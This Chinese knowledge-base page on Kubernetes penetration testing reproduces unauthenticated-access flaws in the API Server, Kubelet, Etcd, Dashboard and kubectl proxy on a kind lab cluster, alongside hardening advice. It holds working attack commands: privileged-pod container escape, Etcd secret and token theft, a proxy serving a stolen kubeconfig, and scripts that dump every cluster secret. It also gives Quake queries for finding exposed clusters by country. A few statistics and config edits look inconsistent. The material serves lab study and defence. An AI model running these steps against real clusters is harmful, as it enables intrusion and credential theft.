---
title: Kubernetes 渗透测试实战：组件未授权访问漏洞复现、kind 环境搭建与 360 Quake 资产测绘分析
description: 系统整理 Kubernetes 核心组件（API Server、Kubelet、Etcd、Dashboard、Kubectl Proxy）未授权访问漏洞复现细节、kind
  本地集群搭建方法，并结合 360 Quake 资产测绘指纹与全球分布统计，形成云原生攻防知识页。
category: program-analysis
tags:
- Kubernetes
- 渗透测试
- 未授权访问
- API Server
- Kubelet
- Etcd
- Dashboard
- Kubectl Proxy
- kind
- 360 Quake
- 资产测绘
- 容器安全
- 云原生安全
date: 2024-01-15
updated: '2026-11-19'
---
## 概述

本页面整理自微信公众号归档文章《Kubernetes实践笔录》，系统记录 **Kubernetes 核心组件未授权访问漏洞复现全流程**、**kind 本地集群快速搭建方法**，以及 **360 Quake 网络空间测绘指纹识别与全球资产分布统计**。内容覆盖 API Server（6443/8080）、Kubelet（10250）、Etcd（2379）、Dashboard、Kubectl Proxy 五大典型攻击面，适合容器安全、云原生攻防、红蓝对抗方向的实战参考。

> **关联页面**：已有知识库页面 [[kubernetes-penetration-testing]] 侧重于「文件上传 Getshell → Dirty COW 提权 → 凭据窃取 → kubectl 侧向探索 → Master 节点调度限制」的完整攻击链复盘，本页面聚焦 **组件层面的未授权访问漏洞复现细节、环境搭建与资产测绘视角**，两者互补，共同构建 Kubernetes 攻防知识体系。

---

## 环境搭建：kind (Kubernetes In Docker)

### 核心组件架构回顾
Kubernetes 集群由 **控制平面节点** 与 **工作节点** 组成，核心组件如下：

| 组件 | 角色 | 默认端口 | 说明 |
|------|------|----------|------|
| kube-apiserver | 控制平面前端 | 6443 (HTTPS)、8080 (HTTP 不安全端口) | 统一入口，所有组件交互均通过 API Server |
| kubelet | 节点代理 | 10250 (HTTPS)、10255 (只读只读端口) | 管理 Pod 生命周期，向 API Server 汇报节点状态 |
| etcd | 键值存储 | 2379 (客户端)、2380 (Peer) | 存储集群所有状态数据（Secret、ConfigMap、Pod 等） |
| kube-scheduler | 调度器 | 10251 | 监听未绑定 Pod，选择节点 |
| kube-controller-manager | 控制器管理器 | 10252 | 运行控制器循环 |
| kube-proxy | 网络代理 | — | 维护节点网络规则，实现 Service 概念 |

> **架构图参考**：归档文章提供的组件拓扑图可对照上表理解数据流向。

### kind 快速部署步骤

```bash
# 1. 下载 kind 二进制 (Linux amd64 示例)
curl -Lo ./kind https://kind.sigs.k8s.io/dl/v0.11.1/kind-$(uname)-amd64
chmod +x ./kind
sudo mv ./kind /usr/local/bin/kind

# 2. 验证安装
kind version

# 3. 安装 kubectl (v1.21.2 示例)
curl -LO https://storage.googleapis.com/kubernetes-release/release/v1.21.2/bin/linux/amd64/kubectl
chmod +x kubectl
sudo mv kubectl /usr/local/bin/kubectl

# 4. 编写集群配置文件 k8s.yaml
cat > k8s.yaml <<'EOF'
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
- role: control-plane
  image: kindest/node:v1.21.1
  extraPortMappings:
  - containerPort: 6443   # API Server
    hostPort: 26443       # 宿主机映射端口，避免冲突
    protocol: TCP
  - containerPort: 10250  # Kubelet
    hostPort: 31250
    protocol: TCP
  - containerPort: 2379   # etcd
    hostPort: 32379
    protocol: TCP
- role: worker
  image: kindest/node:v1.21.1
EOF

# 5. 创建集群
kind create cluster --config k8s.yaml

# 6. 验证节点
kubectl get nodes -o wide
docker ps  # 应看到 control-plane 与 worker 容器
```

**关键点**：
- `extraPortMappings` 将控制平面组件端口映射到宿主机，便于本地复现漏洞
- 生产环境**严禁**直接暴露这些端口至公网
- kind 适合本地开发、CI/CD、漏洞复现，**不适合生产负载**

> **交叉引用**：容器逃逸与宿主机提权技术（Dirty COW、runc CVE-2024-21626、Kubelet 匿名认证利用）详见 [[kubernetes-penetration-testing]]、[[xd-security-privilege-escalation-notes-day58-64]]。

---

## 漏洞复现：五大核心组件未授权访问

### Kubernetes API Server 未授权访问 (6443/8080)

#### 漏洞成因
- **insecure-port (8080)**：HTTP 明文、无认证授权，**已在 v1.20+ 废弃、v1.24 移除**
- **secure-port (6443)**：HTTPS + 证书认证，**若配置 `--anonymous-auth=true` 且 RBAC 未限制 `system:anonymous`/`system:unauthenticated`，则允许匿名访问**

#### 复现步骤
```bash
# 1. 验证匿名访问
curl -k https://<API_SERVER_IP>:6443/api/v1/namespaces/default/pods

# 2. 创建特权 Pod 挂载宿主机根目录 (需指定 nodeName 调度到 worker)
cat > privileged-pod.yaml <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: test-priv
  namespace: default
spec:
  nodeName: kind-worker   # kind 默认 worker 节点名
  containers:
  - name: test-priv
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /host
      name: host
    securityContext:
      privileged: true
  volumes:
  - name: host
    hostPath:
      path: /
      type: Directory
EOF
kubectl apply -f privileged-pod.yaml

# 3. 通过 wscat 执行命令 (需升级为 WebSocket)
wscat -n -c "wss://<API_SERVER_IP>:6443/api/v1/namespaces/default/pods/test-priv/exec?command=whoami&stdout=1&stderr=1&tty=true"
```

#### 关键细节
- **必须指定 `nodeName`**，否则 Pod 处于 `Pending`（Master 默认带 `NoSchedule` 污点）
- `wscat` 需使用 `wss://` 协议，参数包含 `command`、`stdout`、`stderr`、`tty`
- 成功后可在容器内 `chroot /host` 切换至宿主机根目录，实现**容器逃逸**

> **防御**：
> - 关闭 8080 非安全端口 (`--insecure-port=0`)
> - 启用 RBAC 并**移除** `system:anonymous` 与 `system:unauthenticated` 的高危 ClusterRole 绑定
> - 启用 `PodSecurityPolicy` / `PSA` 禁止特权容器、`hostPath` 挂载敏感路径
> - 审计日志监控 `pods/exec`、`pods/attach` 等高危子资源操作

---

### Kubelet 10250 端口未授权访问

#### 漏洞成因
- Kubelet 默认开启 **匿名认证** (`--anonymous-auth=true`) 与 **只读端口** (`--read-only-port=10255`)
- `authorization-mode=AlwaysAllow` 或未配置 Webhook/NodeAuthorizer 时，匿名用户拥有完整 Kubelet API 权限

#### 复现步骤
```bash
# 1. 修改 kubelet 配置开启匿名访问 (kind 环境需进入 control-plane 容器修改)
docker exec -it kind-control-plane sed -i 's/authentication:/authentication:\n  anonymous:\n    enabled: true/' /var/lib/kubelet/config.yaml
docker exec -it kind-control-plane sed -i 's/authorization:/authorization:\n  mode: AlwaysAllow/' /var/lib/kubelet/config.yaml
docker restart kind-control-plane  # 或 systemctl restart kubelet

# 2. 获取 Pod 列表
curl -k https://<NODE_IP>:10250/pods | jq .

# 3. 执行命令 (需 namespace、podName、containerName)
curl -k -X POST "https://<NODE_IP>:10250/run/default/test-priv/nginx" \
  -d "cmd=whoami" \
  -H "Content-Type: application/x-www-form-urlencoded"
```

#### 关键细节
- `/run/{namespace}/{pod}/{container}` 端点执行命令，**等同于 `kubectl exec` 但无需 API Server 认证**
- 结合 `/pods` 枚举目标 Pod 与容器名
- 10255 只读端口可直接 `GET /pods`、`/spec`、`/metrics` 等敏感信息

> **防御**：
> - `--anonymous-auth=false`、`--read-only-port=0`
> - `--authorization-mode=Webhook` 配合 NodeAuthorizer
> - 网络层面：安全组/防火墙**仅允许 Master 节点访问 Worker 10250**
> - 启用 `kubelet` 证书轮换 (`--rotate-certificates=true`)

---

### Etcd 未授权访问 (2379)

#### 漏洞成因
- Etcd 默认**无认证、明文通信**，若直接暴露 2379 端口，**可读写集群所有 Secret、ConfigMap、Pod、Node 等核心对象**
- Kubernetes 将 ServiceAccount Token、TLS 证书、云厂商凭证等均以 Secret 形式存储在 Etcd

#### 复现步骤
```bash
# 1. 暴露 etcd 端口 (kind 需修改 control-plane 静态 Pod 清单)
docker exec -it kind-control-plane sed -i '/- --listen-client-urls/a\    - --advertise-client-urls=http://0.0.0.0:2379' /etc/kubernetes/manifests/etcd.yaml
# 等待 etcd 重启

# 2. 枚举所有 Secret 键
ETCDCTL_API=3 etcdctl --endpoints=http://<CONTROL_PLANE_IP>:2379 \
  get / --prefix --keys-only | grep '/secrets/'

# 3. 读取 kube-system 命名空间下的 clusterrolebinding 关联 Secret (含 Token)
ETCDCTL_API=3 etcdctl --endpoints=http://<CONTROL_PLANE_IP>:2379 \
  get /registry/secrets/kube-system/clusterrolebinding-<xxx> -w json | jq -r .kvs[0].value | base64 -d

# 4. 使用窃取的 Token 访问 API Server
kubectl --insecure-skip-tls-verify -s https://<API_SERVER_IP>:6443 \
  --token="<STOLEN_TOKEN>" -n kube-system get pods
```

#### 关键细节
- Etcd v3 使用 gRPC，**需设置 `ETCDCTL_API=3`**
- Secret 数据为 Base64 编码，**需解码两次**：etcd 存储值 → Base64 → 明文
- 掌握任意 `system:masters` 绑定的 ServiceAccount Token 即等同于集群管理员

> **防御**：
> - **启用 mTLS**：`--peer-client-cert-auth`、`--peer-trusted-ca-file`、`--client-cert-auth`、`--trusted-ca-file`
> - **启用认证**：`--auth-token=simple` 或 JWT，创建 RBAC 用户/角色
> - 网络隔离：Etcd 仅在控制平面内部通信，**绝不暴露至节点网络或公网**
> - 定期加密存储：`--encryption-provider-config` 配置 `aescbc`/`kms` 提供商

---

### Kubernetes Dashboard 未授权访问

#### 漏洞成因
- Dashboard v2.x 默认部署为 **ClusterIP**，但许多教程建议改为 **NodePort/LoadBalancer** 暴露公网
- **未启用 RBAC** 或绑定过度权限的 `ClusterRole`（如 `cluster-admin`）给默认 ServiceAccount
- 登录方式支持 **Token**、**Kubeconfig**，若 Token 泄露或匿名访问开启，可直接登录

#### 复现步骤
```bash
# 1. 部署 Dashboard (v2.2.0 示例)
kubectl apply -f https://raw.githubusercontent.com/kubernetes/dashboard/v2.2.0/aio/deploy/recommended.yaml

# 2. 修改 Service 类型为 NodePort (便于本地访问)
kubectl -n kubernetes-dashboard patch svc kubernetes-dashboard -p '{"spec":{"type":"NodePort"}}'

# 3. 创建管理员 ServiceAccount 并绑定 cluster-admin
cat > dashboard-admin.yaml <<'EOF'
apiVersion: v1
kind: ServiceAccount
metadata:
  name: dashboard-admin
  namespace: kubernetes-dashboard
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: dashboard-admin-crb
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: cluster-admin
subjects:
- kind: ServiceAccount
  name: dashboard-admin
  namespace: kubernetes-dashboard
EOF
kubectl apply -f dashboard-admin.yaml

# 4. 获取登录 Token
kubectl -n kubernetes-dashboard create token dashboard-admin

# 5. 浏览器访问 https://<NODE_IP>:<NodePort>，选择 Token 登录

# 6. 界面创建特权 Pod (勾选 Privileged、挂载 /host) → Getshell
```

#### 关键细节
- **特权 Pod + hostPath 挂载 `/`** = 容器逃逸 → 宿主机 Root
- Dashboard 权限即绑定 ServiceAccount 的 RBAC 权限，**最小权限原则**至关重要
- 生产环境建议：**仅通过 `kubectl proxy` 本地访问**，或配合 OAuth2/OIDC (Dex、Keycloak) 统一认证

> **防御**：
> - 删除默认 `kubernetes-dashboard` ServiceAccount 的高危绑定
> - 启用 `Dashboard` 自带的 `--enable-skip-login=false`、`--authentication-mode=token`
> - 部署在**受信任网络**，配合 Ingress + mTLS + WAF
> - 审计 Dashboard 创建/更新 Pod、Exec 等高危操作

---

### Kubectl Proxy 不安全使用

#### 漏洞成因
- `kubectl proxy` 默认监听 `127.0.0.1:8001`，**仅允许本地回环访问**
- 若使用 `--address=0.0.0.0 --accept-hosts='^.*$'`，**将本地 kubeconfig 权限暴露至网络任意主机**，相当于把「管理员凭据」变成了「无需凭据的公开代理」

#### 复现步骤
```bash
# 攻击者视角：在受控主机启动危险代理
kubectl --insecure-skip-tls-verify proxy \
  --accept-hosts='^.*$' \
  --address=0.0.0.0 \
  --port=8009 \
  --kubeconfig=/path/to/stolen/admin.conf   # 窃取的凭据

# 任意主机访问代理即可获得集群权限
curl http://<ATTACKER_IP>:8009/api/v1/nodes
curl http://<ATTACKER_IP>:8009/api/v1/namespaces/kube-system/pods
```

#### 关键细节
- **代理继承 kubeconfig 的完整权限**，无额外认证
- 常见于开发人员为调试方便在跳板机/云服务器长期运行
- 结合 `kubectl port-forward` 同理可滥用

> **防御**：
> - **严禁**在非受信网络接口运行 `kubectl proxy/port-forward`
> - 使用 `kubectl --server` 直连 API Server，配合短期凭据 (OIDC、Webhook Token)
> - 审计进程列表、网络连接，发现异常 `kubectl proxy` 进程即告警
> - CI/CD 流水线使用 **ServiceAccount + RBAC + 短期 Token**，禁止挂载管理员 kubeconfig

---

## Quake 资产测绘：指纹识别与全球分布统计

### 核心指纹语法

| 组件 | Quake 搜索语法 | 说明 |
|------|----------------|------|
| API Server (6443) | `port:"6443" and response:"apis"` | HTTPS 端口返回 `/apis` 路径列表 |
| API Server (8080) | `port:"8080" and response:"kubernetes"` | 非安全端口常返回版本信息 |
| Kubelet (10250/10255) | `port:"10250" and response:"kubelet"` | `/metrics`、`/pods` 等端点特征 |
| Etcd (2379) | `port:"2379" and response:"etcd"` | `/version`、`/health` 端点 |
| Dashboard | `title:"Kubernetes Dashboard"` | 登录页面标题特征 |
| 通用指纹 | `app:"Google_kubernetes"` | Quake 内置 Web 指纹库标识 |

> **实战技巧**：组合语法 `port:"6443" and response:"apis" and country:"CN"` 可定向发现中国区暴露资产。

### 全球资产分布统计 (截至 2022-01)

| 排名 | 国家/地区 | 资产数量 | 占比 (Top 10 内) |
|------|-----------|----------|------------------|
| 1 | 美国 | 66,132 | 55.41% |
| 2 | 爱尔兰 | 14,308 | 11.99% |
| 3 | 德国 | 13,657 | 11.45% |
| 4 | 中国 | 6,667 | 5.59% |
| 5 | 荷兰 | 3,892 | 3.26% |
| 6 | 英国 | 3,105 | 2.60% |
| 7 | 法国 | 2,876 | 2.41% |
| 8 | 加拿大 | 2,543 | 2.13% |
| 9 | 日本 | 2,118 | 1.78% |
| 10 | 新加坡 | 1,987 | 1.67% |
| **合计** | **全球 56 国/地区** | **129,033** | **100%** |

**洞察**：
- 资产高度集中于 **云厂商数据中心密集地区** (美、爱尔兰、德、荷)
- 中国资产量全球第 4，但**人均暴露风险较高** (中小企业运维能力参差不齐)
- 爱尔兰占比异常高，主要源于 **AWS/GCP/Azure 欧洲区可用区** 集中部署

> **关联页面**：资产测绘方法论与工具链 (Quake、FOFA、Chaos、OneForAll、ARL) 详见 [[src-asset-collection-vulnerability-hunting-workflow]]、[[arl-continuous-asset-monitoring-fingerprint-detection]]、[[quake-search-syntax-usage-tips]]。

---

## 检测与防御矩阵 (MITRE ATT&CK 映射)

| 攻击阶段 | 技术 (TTP) | MITRE ATT&CK ID | 检测建议 | 缓解措施 |
|----------|------------|-----------------|----------|----------|
| **初始访问** | API Server 匿名访问 | T1190, T1068 | 审计日志监控 `system:anonymous` 用户 `list/watch/create` pods/exec | 关闭 8080、RBAC 移除匿名绑定、启用 PSA |
| **初始访问** | Kubelet 匿名执行 | T1190, T1609 | 节点审计 `/run` 端点调用、Falco 规则 `kubelet_exec` | `--anonymous-auth=false`、`--authorization-mode=Webhook` |
| **凭据获取** | Etcd 明文窃取 Secret | T1552.004, T1528 | 网络流量监控 2379 端口异常连接、FIM 监控 etcd 数据目录 | 启用 mTLS+认证、加密存储、网络隔离 |
| **横向移动** | Dashboard 特权 Pod 逃逸 | T1610, T1611 | 运行时安全监控 `privileged=true`、`hostPath=/` Pod 创建 | PSA Restricted、禁止默认 SA 绑定 cluster-admin |
| **持久化** | Kubectl Proxy 长期运行 | T1505.003, T1098 | 进程审计 `kubectl proxy --address=0.0.0.0`、网络连接基线 | 禁止公网接口运行代理、短期凭据、零信任网关 |
| **影响** | 容器逃逸挖矿/勒索 | T1496, T1489 | 容器运行时异常进程/网络/文件监控、镜像签名验证 | 只读根文件系统、非 root 用户、Seccomp/AppArmor/SELinux |

> **工具链推荐**：
> - **审计日志**：`kube-audit`、`falco`、`tracee`、`tetragon`
> - **运行时安全**：`sysdig`、`falco`、`kube-hunter`、`kube-bench` (CIS Benchmark)
> - **镜像供应链**：`cosign`/`notation` 签名验证、`syft`/`grype` SBOM 扫描
> - **网络策略**：`cilium`/`calico` NetworkPolicy、Service Mesh (Istio/Linkerd) mTLS

---

## 实战速查脚本

```bash
# 1. 一键枚举全集群 Secret (含解码)
kubectl get secrets -A -o json | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name) \(.data | to_entries[] | "\(.key)=\(.value|@base64d)")"'

# 2. 导出所有 ServiceAccount Token (v1.24+ 使用 TokenRequest API)
for ns in $(kubectl get ns -o name | cut -d/ -f2); do
  for sa in $(kubectl get sa -n $ns -o name | cut -d/ -f2); do
    token=$(kubectl create token $sa -n $ns --duration=1h 2>/dev/null)
    [[ -n $token ]] && echo "[$ns] $sa: $token"
  done
done

# 3. 检查当前用户/攻击者权限边界
kubectl auth can-i --list
kubectl auth can-i create pods --all-namespaces
kubectl auth can-i get secrets --all-namespaces
kubectl auth can-i '*' '*' --all-namespaces  # 是否为 cluster-admin

# 4. 发现暴露的高危端口 (需在节点网络内执行)
for port in 6443 8080 10250 10255 2379 2380; do
  ss -lntp | grep ":$port " && echo "PORT $port LISTENING on $(hostname)"
done

# 5. 快速检测匿名访问 (需安装 kube-hunter 或手工 curl)
curl -k -s -o /dev/null -w "%{http_code}" https://<API_SERVER>:6443/api/v1/namespaces/default/pods
# 200 = 匿名可列举 Pods
```

---

## 相关知识库页面索引

| 方向 | 页面 | 核心内容 |
|------|------|----------|
| **完整攻击链复盘** | [[kubernetes-penetration-testing]] | 文件上传 → Dirty COW 提权 → 凭据窃取 → kubectl 侧向 → Master 污点限制 |
| **提权技术体系** | [[xd-security-privilege-escalation-notes-day58-64]] | Linux/Windows 提权、Dirty COW、烂土豆、DLL 劫持、SUID、内核漏洞 |
| **内网横向与隧道** | [[internal-network-pivoting-techniques]] | frp/SSH/Cobalt Strike SMB Beacon/iox 协议对抗、横向移动全技术栈 |
| **C2 基础设施隐匿** | [[cobalt-strike-external-c2-smb-beacon]] | SMB Beacon、External C2、命名管道通信、流量融合、域前置 |
| **Webshell 与 WAF 绕过** | [[php-webshell-fundamentals-chopper-analysis]]、[[xd-security-waf-bypass-techniques-day46-49]] | PHP 一句话、蚁剑/菜刀/哥斯拉连接、Content-Type 绕过、Payload 变异 |
| **资产测绘与指纹** | [[src-asset-collection-vulnerability-hunting-workflow]]、[[quake-search-syntax-usage-tips]]、[[arl-continuous-asset-monitoring-fingerprint-detection]] | Quake/FOFA/Chaos/OneForAll/ARL 组合侦察、自定义指纹、持续化监控 |
| **应急响应与溯源** | [[xd-security-incident-response-notes]] | 日志分析、Webshell 查杀、勒索病毒处置、攻击溯源工具链 (ir-rescue、LogonTracer、GScan) |
| **CTF/靶场实战** | [[vulnhub-platform-resource-index]]、[[ctf-training-platforms-collection]] | VulnHub 750+ 靶机、BWVS/Pikachu/Webug/Sqlilabs/Uploadlabs 等靶场合集 |
| **容器逃逸进阶** | (待创建) | CVE-2024-21626 runc、CVE-2023-5528 Kubelet、CVE-2022-0811 CRI-O、针对性检测规则 |

---

## 小结与防御建议

1. **最小权限原则贯穿始终**
   - ServiceAccount 仅挂载必要 Secret，RBAC 细粒度到 `Namespace/Resource/Verb`
   - 移除 `system:anonymous`、`system:unauthenticated` 所有高危 ClusterRoleBinding
   - Dashboard 等附加组件**严禁**绑定 `cluster-admin`

2. **网络层面「零信任」隔离**
   - 控制平面组件 (API Server、Etcd、Scheduler、Controller Manager) **仅在控制平面内部通信**
   - Worker 节点 Kubelet 10250 **仅允许 Master 节点访问** (安全组/NetworkPolicy)
   - 所有组件**强制 mTLS**，证书自动轮换 (`--rotate-certificates`)

3. **运行时安全与审计全覆盖**
   - 启用 **Kubernetes Audit Log** (至少 `Metadata` 级别，高危资源 `RequestResponse`)
   - 部署 **Falco/Tracee/Tetragon** 检测：特权容器创建、hostPath 挂载敏感路径、匿名用户高危操作、容器逃逸系统调用
   - 启用 **Pod Security Admission (PSA) Restricted** 策略，禁止 `privileged`、`hostNetwork`、`hostPID`、`hostPath` 等

4. **凭据全生命周期管理**
   - 弃用静态 `kubeconfig`，**统一接入 OIDC/OAuth2** (Dex、Keycloak、云厂商 IAM)
   - ServiceAccount Token 投影 (`TokenRequest` API) 替代长期 Secret Token
   - Etcd 启用 **加密存储** (`aescbc`/`kms`)，定期轮换加密密钥

5. **镜像供应链与准入控制**
   - 强制镜像签名验证 (`cosign`/`notation` + `sigstore`/`Rekor`)
   - 准入控制器拦截：未签名镜像、`latest` 标签、高危镜像 (CVE 扫描不通过)
   - 运行时镜像完整性校验 (IMA/EVM、dm-verity、Falco 文件监控)

6. **持续化资产测绘与暴露面管理**
   - 纳入 **Quake/FOFA/Shodan** 定期扫描公网资产，监控 6443/8080/10250/2379/8443 等高危端口
   - 结合 **ARL/OneForAll/Chaos** 子域名枚举发现测试/预发环境集群
   - 新漏洞披露后 24h 内完成指纹编写 (Quake/FOFA/ARL-Finger-ADD) 与全网资产定位

---

> **页面维护提示**：本页面聚焦「组件未授权访问漏洞复现、kind 环境搭建、Quake 资产测绘」。后续可扩展以下进阶专题，形成完整的 **云原生攻防知识体系**：
> - 容器逃逸深度解析 (runc CVE-2024-21626、Kubelet 匿名认证 RCE、CRI-O CVE-2022-0811、容器镜像劫持)
> - Kubernetes 供应链攻击 (恶意镜像、依赖混淆、CI/CD 投毒、Admission Webhook Bypass)
> - 多集群/混合云横向移动 (Cluster Federation、KubeFed、Cluster API、跨云 VPC Peering)
> - eBPF 运行时安全原理与规则编写 (Tetragon、Cilium、Inspektor Gadget)
> - 云厂商托管 K8s (EKS/GKE/AKS/ACK) 特有攻击面与配置审计基线

---

## 来源

- 微信公众号归档文章：《Kubernetes实践笔录》(0x6270安全团队)
- 360 Quake 网络空间测绘平台公开统计数据
- Kubernetes 官方文档、CIS Kubernetes Benchmark、MITRE ATT&CK for Containers
- [360Quake空间测绘-202011-202304_32](../sources/360Quake空间测绘-202011-202304_32.md)
